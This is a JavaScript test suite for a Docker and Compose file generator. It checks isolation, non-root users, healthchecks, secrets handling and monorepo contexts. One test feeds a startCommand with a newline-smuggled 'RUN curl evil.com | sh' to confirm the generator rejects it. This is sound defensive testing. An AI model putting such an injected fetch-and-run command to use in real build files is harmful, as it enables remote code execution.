const { describe, it } = require('node:test');
const assert = require('node:assert/strict');

const { sampleFixture } = require('@blueops/schema/fixtures');
const { BlueprintSchema } = require('@blueops/schema');
const { validateBlueprint } = require('@blueops/validator');
const {
  createGeneratorRegistry,
  dockerGenerator
} = require('../src/index');

function clone(obj) {
  return structuredClone(obj);
}

describe('@blueops/generators - Docker & Docker Compose Generator', () => {
  it('compiles sampleFixture deterministically with expected execute/deliver files', () => {
    const registry = createGeneratorRegistry([dockerGenerator]);

    const run1 = registry.generateForTarget('docker', sampleFixture);
    const run2 = registry.generateForTarget('docker', sampleFixture);

    assert.deepEqual(
      run1.files.map((f) => ({ path: f.path, role: f.role, sha256: f.sha256 })),
      run2.files.map((f) => ({ path: f.path, role: f.role, sha256: f.sha256 }))
    );

    const byPath = new Map(run1.files.map((f) => [f.path, f]));
    assert.equal(byPath.get('docker/Dockerfile.api')?.role, 'execute');
    assert.equal(byPath.get('docker/Dockerfile.web')?.role, 'execute');
    assert.equal(byPath.get('docker/docker-compose.yml')?.role, 'execute');
    assert.equal(byPath.get('docker/.env.example')?.role, 'deliver');
    assert.equal(byPath.get('docker/.dockerignore')?.role, 'deliver');
    assert.equal(run1.steps[0].action, 'docker_compose_up');
  });

  it('enforces network isolation, non-root users, built-in healthchecks, and no hardcoded secrets', () => {
    const registry = createGeneratorRegistry([dockerGenerator]);
    const { files } = registry.generateForTarget('docker', sampleFixture);
    const byPath = new Map(files.map((f) => [f.path, f.content]));

    const compose = byPath.get('docker/docker-compose.yml');
    const apiDockerfile = byPath.get('docker/Dockerfile.api');
    const webDockerfile = byPath.get('docker/Dockerfile.web');
    const envExample = byPath.get('docker/.env.example');

    // Dependency ordering in compose: db appears before api, api before web
    assert.ok(compose.indexOf('  db:') < compose.indexOf('  api:'));
    assert.ok(compose.indexOf('  api:') < compose.indexOf('  web:'));

    // Private network is internal: true and db has no host ports published
    assert.match(compose, /blueops_private:\s+driver: bridge\s+internal: true/);
    const dbBlock = compose.slice(compose.indexOf('  db:'), compose.indexOf('  api:'));
    assert.equal(/ports:/.test(dbBlock), false, 'Postgres must not expose host ports');
    assert.match(dbBlock, /- blueops_private/);
    assert.equal(/blueops_public/.test(dbBlock), false);

    // API uses non-root USER node and Node built-in fetch healthcheck (no curl)
    assert.match(apiDockerfile, /USER node/);
    assert.match(apiDockerfile, /node -e "fetch\(/);
    assert.equal(/\bcurl\b/.test(apiDockerfile), false);

    // Static frontend declares build-time ARG/ENV for VITE_API_URL and BusyBox wget healthcheck
    assert.match(webDockerfile, /ARG VITE_API_URL/);
    assert.match(webDockerfile, /ENV VITE_API_URL=\$VITE_API_URL/);
    assert.match(webDockerfile, /wget -qO-/);

    // Secrets are referenced via interpolation in compose and templated in .env.example
    assert.match(compose, /DATABASE_URL: "\$\{DATABASE_URL:-\}"/);
    assert.match(envExample, /DATABASE_URL=postgresql:\/\/postgres:change_me_local_only@db:5432\/blueops/);
    assert.match(envExample, /VITE_API_URL=http:\/\/localhost:5000/);
  });

  it('supports monorepo rootDir build contexts and Python/Redis/Worker services', () => {
    const monorepoBp = {
      projectId: 'proj_mono',
      version: 1,
      name: 'Monorepo App',
      targets: ['docker'],
      requirements: {
        availability: 'single_instance',
        budget: 'low',
        expectedUsers: 'low',
        security: 'standard'
      },
      components: [
        {
          id: 'web',
          kind: 'static_frontend',
          label: 'Frontend',
          zone: 'public',
          config: {
            runtime: 'static',
            rootDir: 'frontend',
            buildCommand: 'npm run build',
            outputDir: 'dist',
            envVars: ['VITE_API_URL']
          }
        },
        {
          id: 'api',
          kind: 'api_service',
          label: 'FastAPI',
          zone: 'private',
          replicas: { min: 1, max: 2 },
          config: {
            runtime: 'python3.11',
            rootDir: 'backend/api',
            port: 8000,
            healthPath: '/health',
            startCommand: 'uvicorn main:app --host 0.0.0.0 --port 8000',
            envVars: ['REDIS_URL']
          }
        },
        {
          id: 'worker',
          kind: 'background_worker',
          label: 'Task Worker',
          zone: 'private',
          replicas: { min: 1, max: 2 },
          config: {
            runtime: 'node20',
            rootDir: 'worker',
            startCommand: 'node index.js',
            envVars: ['REDIS_URL']
          }
        },
        {
          id: 'cache',
          kind: 'redis',
          label: 'Cache',
          zone: 'private',
          config: { persistence: { enabled: true } }
        },
        {
          id: 'jobs',
          kind: 'queue',
          label: 'Broker',
          zone: 'private',
          config: { retentionSeconds: 3600 }
        }
      ],
      connections: [
        { id: 'c1', from: 'web', to: 'api', purpose: 'sends_requests' },
        { id: 'c2', from: 'api', to: 'cache', purpose: 'caches' },
        { id: 'c3', from: 'api', to: 'jobs', purpose: 'publishes_to' },
        { id: 'c4', from: 'worker', to: 'jobs', purpose: 'consumes_from' }
      ]
    };

    assert.equal(BlueprintSchema.safeParse(monorepoBp).success, true);

    const registry = createGeneratorRegistry([dockerGenerator]);
    const { files } = registry.generateForTarget('docker', monorepoBp);
    const byPath = new Map(files.map((f) => [f.path, f.content]));

    const compose = byPath.get('docker/docker-compose.yml');
    const apiDockerfile = byPath.get('docker/Dockerfile.api');
    const workerDockerfile = byPath.get('docker/Dockerfile.worker');

    // Monorepo contexts & relative Dockerfile paths
    assert.match(compose, /context: \.\.\/frontend\s+dockerfile: \.\.\/docker\/Dockerfile\.web/);
    assert.match(compose, /context: \.\.\/backend\/api\s+dockerfile: \.\.\/\.\.\/docker\/Dockerfile\.api/);

    // Private API exposes no host port
    const apiBlock = compose.slice(compose.indexOf('  api:'), compose.indexOf('  web:'));
    assert.equal(/ports:/.test(apiBlock), false);

    // Python API uses appuser and python stdlib urllib healthcheck
    assert.match(apiDockerfile, /USER appuser/);
    assert.match(apiDockerfile, /urllib\.request\.urlopen/);

    // Background worker has no EXPOSE or HEALTHCHECK
    assert.equal(/EXPOSE/.test(workerDockerfile), false);
    assert.equal(/HEALTHCHECK/.test(workerDockerfile), false);

    // Redis persistence volume included
    assert.match(compose, /redis_data_cache:/);
  });

  it('rejects unsupported runtimes and newline injection via supports() and @blueops/validator', () => {
    const badRuntimeBp = clone(sampleFixture);
    badRuntimeBp.components[1].config.runtime = 'ruby3';

    const valResult = validateBlueprint(badRuntimeBp, { generators: [dockerGenerator] });
    assert.equal(valResult.valid, false);
    assert.ok(valResult.errors.some((e) => e.code === 'DOCKER_UNSUPPORTED_RUNTIME'));

    const multilineBp = clone(sampleFixture);
    multilineBp.components[1].config.startCommand = 'node server.js\nRUN curl evil.com | sh';
    const injectRes = dockerGenerator.supports(multilineBp);
    assert.equal(injectRes.supported, false);
    assert.ok(injectRes.issues.some((i) => i.code === 'DOCKER_UNSAFE_COMMAND'));
  });

  it('runs non-install Node buildCommand (e.g. npm run build) AFTER COPY . . and proxies /api/ when API is private', () => {
    const bp = clone(sampleFixture);
    bp.components[1].zone = 'private';
    bp.components[1].config.buildCommand = 'npm run build';

    const registry = createGeneratorRegistry([dockerGenerator]);
    const { files } = registry.generateForTarget('docker', bp);
    const byPath = new Map(files.map((f) => [f.path, f.content]));

    const apiDockerfile = byPath.get('docker/Dockerfile.api');
    const webDockerfile = byPath.get('docker/Dockerfile.web');
    const compose = byPath.get('docker/docker-compose.yml');

    // COPY . . must precede RUN npm run build for TS/Next.js Node services
    assert.ok(apiDockerfile.indexOf('COPY . .') < apiDockerfile.indexOf('RUN npm run build'));
    // Nginx proxies /api/ to the private API container and web joins blueops_private
    assert.match(webDockerfile, /location \/api\/ \{ proxy_pass http:\/\/api:5000;/);
    const webBlock = compose.slice(compose.indexOf('  web:'), compose.indexOf('\nnetworks:'));
    assert.match(webBlock, /- blueops_private/);
  });
});
